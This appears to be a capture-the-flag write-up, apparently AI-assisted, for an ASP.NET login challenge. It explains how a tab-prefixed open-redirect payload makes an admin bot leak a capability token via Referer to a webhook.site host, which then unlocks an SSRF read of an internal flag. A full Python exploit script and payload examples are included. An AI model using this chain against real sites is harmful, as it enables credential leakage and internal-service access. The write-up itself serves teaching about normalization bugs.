<!-- Archive Writeup — Login_page (LemonTea, NHNC 2026) -->

# Login_page — LemonTea (500 pts)

**Flag:** `NHNC{I_F0und_th1s_r3dir3ct_1ssu3_by_r3ading_th3_s0rc3_1n_d0t_N3T_e76fe46b95d64c13b8fe1d735358968d}`

## Challenge

> I don't know how to type the description XD
>
> Remote: `http://tpe.chal2.teagod.tech:8002/`
> Note: This is not the part of the challenge please don't attack it

The remote URL is a per-player instancer (`Jimmy01240397/CTF-Instancer`) — you paste a CTFd access token
and it spins up a private, time-limited instance of the real target at `http://<instance-id>.chal2.teagod.tech:8002/`.
The handout is `chal.zip`, the ASP.NET (.NET) project's published output.

## Recon

`chal.zip` unzips to a self-contained ASP.NET Core minimal-API app (`Login-page.dll` + assets). It was
decompiled locally with ILSpy (`Login-page.decompiled.cs`, `Login-page.il`) inside `sandbox/box` (untrusted
handout code never runs on the host — HARD RULE #2). Reading the decompiled `Main`/routing table showed the
app wires up:

- **Cookie auth** (`AddAuthentication("Cookies")`, `options.LoginPath = "/login"`,
  `options.ReturnUrlParameter = "ReturnUrl"`) and an `"AdminOnly"` policy requiring a `role=admin` claim.
- `GET /login` — if the request has a `secret` or `ReturnUrl` query parameter, it signs the caller in
  (as `admin` only if `secret` equals a random server-generated `ADMIN_SECRET`, else as `user`/`victim`)
  and returns a plain text response. Otherwise it serves `login.html`.
- `POST /submit` — takes a raw-body URL, rejects it if it contains `\r`, `\n`, `#`, or literally starts
  with `//` (`text2.StartsWith("//")` → `"same-origin path required"`), otherwise force-prefixes a leading
  `/` and pushes it onto an in-memory `ConcurrentQueue<string>` (`submitQueue`) — this is the admin-bot's
  work queue.
- `GET /admin/hint-token` (**`[Authorize(Policy = "AdminOnly")]`**) — returns a short-lived, HMAC-signed,
  single-use **capability** token: `{r: resourcePath, t: token, n: nonce, ts, sig}`, base64url-encoded.
  `resourcePath` is a random 14-char GUID-derived path known only to the server.
- `GET <resourcePath>?target=<url>&cap=<capability>` — validates the capability (resource match, freshness
  window, HMAC signature via `HMACSHA256(capabilityKey, ...)` compared with `CryptographicOperations.
  FixedTimeEquals`, single-use via `tokenStore.TryRemove`), then requires `target` to be an HTTP(S) URL
  pointing at a **loopback** address — i.e. an authenticated **SSRF proxy**.
- A second internal Kestrel app bound to `http://127.0.0.1:9000/flag` returns the real flag — reachable
  only through that SSRF proxy, never directly from the internet.
- An **admin bot** loop: dequeues a path from `submitQueue`, logs itself in as admin (using the real,
  in-process `ADMIN_SECRET`), fetches `/admin/hint-token` to mint a capability, appends `cap=<capability>`
  to the attacker-submitted queued path, and fetches that URL with `AllowAutoRedirect = false` so the app
  itself walks any redirect chain (up to 5 hops) by hand:
  ```csharp
  string text4 = Regex.Replace(originalString, "(?i)%0[9ad]|[\t\r\n]", "");
  if (text4.StartsWith("//")) text4 = curUri.Scheme + ":" + text4;
  ```
  For each hop it strips `%09`/`%0a`/`%0d`/tab/CR/LF from the `Location` header, and if the resulting
  authority differs from the origin it just came from, it treats the hop as **cross-origin**: it spins up
  a *fresh* `HttpClientHandler` (still `AllowAutoRedirect = false`) and issues the cross-origin GET carrying
  a `Referer` header set to the **previous** (same-origin) URL — the one that still has `?cap=<capability>`
  in its query string.

So the shape of the intended path is: get the admin bot to fetch a URL you control, on the *same* origin,
that carries the one-shot `cap=`, then get it to redirect off-site while it's still holding that URL as its
`Referer` — the bot will leak the capability to you via the `Referer` header of the cross-origin request.

## Vulnerability / key insight

Two independent open-redirect defenses exist and both get defeated by the same trick:

1. **`/submit`'s own guard** only blocks a URL that *literally* starts with `"//"`. A leading tab (`%09`,
   or any of `%09`/`%0a`/`%0d`/raw `\t`/`\r`/`\n` once decoded) before the `//` is not rejected, because
   `text2.StartsWith("//")` is a strict prefix check on the *raw* string.
2. **The bot's own "hardening"** — the tab-stripping `Regex.Replace(... "(?i)%0[9ad]|[\t\r\n]", "")` on the
   *redirect target* it receives — is applied *after* the value has already round-tripped through the
   server as a `Location` (or, functionally, a redirect-carrying response derived from an untrusted
   `ReturnUrl`/queued-path value) and after the value has already passed the `/submit` same-origin check.
   Stripping the control character out of `/\t//attacker-host/nonce` turns it into `//attacker-host/nonce`
   — a scheme-relative URL that `Uri.TryCreate` happily resolves to an absolute, cross-origin destination.
   The *same* character that let the payload slip past the naive `StartsWith("//")` filter is exactly what
   the bot's own sanitizer throws away right before deciding "is this still my origin?".

This is the general lesson: **a same-origin/redirect-target validator and the code that later *consumes*
that value must agree on normalization.** Here the validator rejects a literal `//` prefix but the
consumer normalizes away control characters *first* and only then checks the origin — so anything that is
"not `//`" to the validator but "becomes `//`" to the consumer sails through. This is the classic
tab/CRLF-prefixed open-redirect bypass (`/\t//evil.com`, `/%0d%0a//evil.com`, etc.) applied here not to a
browser but to a bespoke admin-bot HTTP client written to *defend against* exactly this class of bug —
and still getting the order of operations (strip control chars → then compare authority) wrong.

Because the capability itself is a HMAC-signed, single-use, ~60s-window token, there is no way to brute
force or replay it — the only way to obtain a valid `cap=` for the SSRF proxy is to make the admin bot
disclose one it already minted for itself, and the `Referer` leak on the forced cross-origin hop is exactly
that disclosure channel.

## Exploitation

1. Confirm the `/submit` → admin-bot → `/admin/hint-token` → SSRF-proxy chain by reading the decompiled
   source (above) and, separately, black-box probing `/login?ReturnUrl=...` and `/submit` with tab/CRLF
   variants to confirm the origin-check bypass survives end-to-end.
2. Stand up a public, attacker-controlled catch-all endpoint to receive the leaked `Referer` — a fresh
   `webhook.site` token, unique per run, tagged with a random nonce so multiple concurrent solves/attempts
   never cross-contaminate.
3. `POST /submit` with body `/login?ReturnUrl=/%09/<webhook-host>/<nonce>` — this is a same-origin-looking
   path (starts with `/`, no literal `//`, no `\r`/`\n`/`#`) that queues cleanly.
4. Poll the webhook.site inbox for a request whose URL contains the nonce; read the `Referer` header off
   that request. It contains the bot's own `<resourcePath>?cap=<capability>` URL as a query string — parse
   out `cap`.
5. Redeem the leaked, still-fresh, single-use capability directly against the SSRF proxy:
   `GET <resourcePath>?target=http%3A%2F%2F127.0.0.1%3A9000%2Fflag&cap=<capability>` — the proxy fetches
   the internal `/flag` service and returns its body, which contains the flag.

`solve/attempt-codex-01/solve_webhook.py` (curated into `writeup/submission/solve/solve_webhook.py`)
automates steps 2–5 end-to-end:

```python
#!/usr/bin/env python3
import base64
import json
import os
import re
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("CHAL_BASE", "http://e2fa2d5b91cb42dcb097903c4734e2e10.chal2.teagod.tech:8002").rstrip("/")
WEBHOOK = "https://webhook.site"
FLAG_RE = re.compile(r"NHNC\{[^}]+\}")


def request(method, url, data=None, headers=None, timeout=10):
    body = None if data is None else data.encode()
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def make_token():
    status, body = request("POST", f"{WEBHOOK}/token", timeout=10)
    if status not in (200, 201):
        raise RuntimeError(f"webhook token failed: {status} {body[:100]}")
    return json.loads(body)["uuid"]


def submit_payload(host, nonce):
    payload = f"/login?ReturnUrl=/%09/{host}/{nonce}"
    status, body = request("POST", BASE + "/submit", payload, {"User-Agent": "codex-webhook-solve/1.0"}, timeout=8)
    print(f"submit status={status} body={body!r} payload={payload}", flush=True)
    if status != 200 or "queued" not in body:
        raise RuntimeError("submit failed")


def b64url_json(value):
    pad = "=" * ((4 - len(value) % 4) % 4)
    return json.loads(base64.urlsafe_b64decode(value + pad).decode())


def poll_for_cap(token, nonce, deadline):
    api = f"{WEBHOOK}/token/{token}/requests?sorting=newest"
    while time.time() < deadline:
        status, body = request("GET", api, timeout=8)
        if status == 200:
            data = json.loads(body)
            for item in data.get("data", []):
                if nonce not in item.get("url", ""):
                    continue
                headers = {k.lower(): v for k, v in item.get("headers", {}).items()}
                refs = headers.get("referer") or headers.get("referrer") or []
                if isinstance(refs, str):
                    refs = [refs]
                for ref in refs:
                    qs = urllib.parse.parse_qs(urllib.parse.urlparse(ref.replace("\\u0026", "&")).query)
                    cap = (qs.get("cap") or [""])[0]
                    if cap:
                        packed = b64url_json(cap)
                        return packed["r"], cap, ref, item
        time.sleep(0.25)
    raise TimeoutError("no webhook callback with capability")


def fetch_flag(resource_path, cap):
    target = urllib.parse.quote("http://127.0.0.1:9000/flag", safe="")
    url = f"{BASE}{resource_path}?target={target}&cap={urllib.parse.quote(cap, safe='')}"
    status, body = request("GET", url, headers={"User-Agent": "codex-webhook-solve/1.0"}, timeout=8)
    print(f"resource status={status} body={body!r}", flush=True)
    match = FLAG_RE.search(body)
    if not match:
        raise RuntimeError("flag not found")
    return match.group(0)


def main():
    nonce = "codex-" + secrets.token_hex(6)
    token = make_token()
    host = f"{token}.webhook.site"
    print(f"webhook_host={host} nonce={nonce}", flush=True)
    submit_payload(host, nonce)
    resource_path, cap, ref, item = poll_for_cap(token, nonce, time.time() + 35)
    print(f"callback_url={item.get('url')} resource_path={resource_path} cap_len={len(cap)} referer={ref}", flush=True)
    flag = fetch_flag(resource_path, cap)
    print(flag, flush=True)


if __name__ == "__main__":
    main()
```

Run against a live instance with `CHAL_BASE=http://<instance-id>.chal2.teagod.tech:8002 python3 solve_webhook.py`.

## Flag + lesson

`NHNC{I_F0und_th1s_r3dir3ct_1ssu3_by_r3ading_th3_s0rc3_1n_d0t_N3T_e76fe46b95d64c13b8fe1d735358968d}`

It worked because the app shipped *two* separate open-redirect defenses — a same-origin prefix check on
`/submit` and a control-character-stripping sanitizer in the admin bot's own redirect follower — that each
assumed the other layer's normalization, leaving a gap exactly wide enough for a tab-prefixed `//` payload
to slip through both. The reusable lesson: whenever a system validates a "safe" URL/path in one place and
then a *different* piece of code later normalizes and re-parses that same value, check whether the two use
the same normalization rules — mismatched normalization (not missing normalization) is what turns a
same-origin redirect guard into an open redirect, and here that open redirect chained into a real secret
disclosure (a capability token leaked via `Referer`) that unlocked an authenticated SSRF read of an
internal-only flag service.
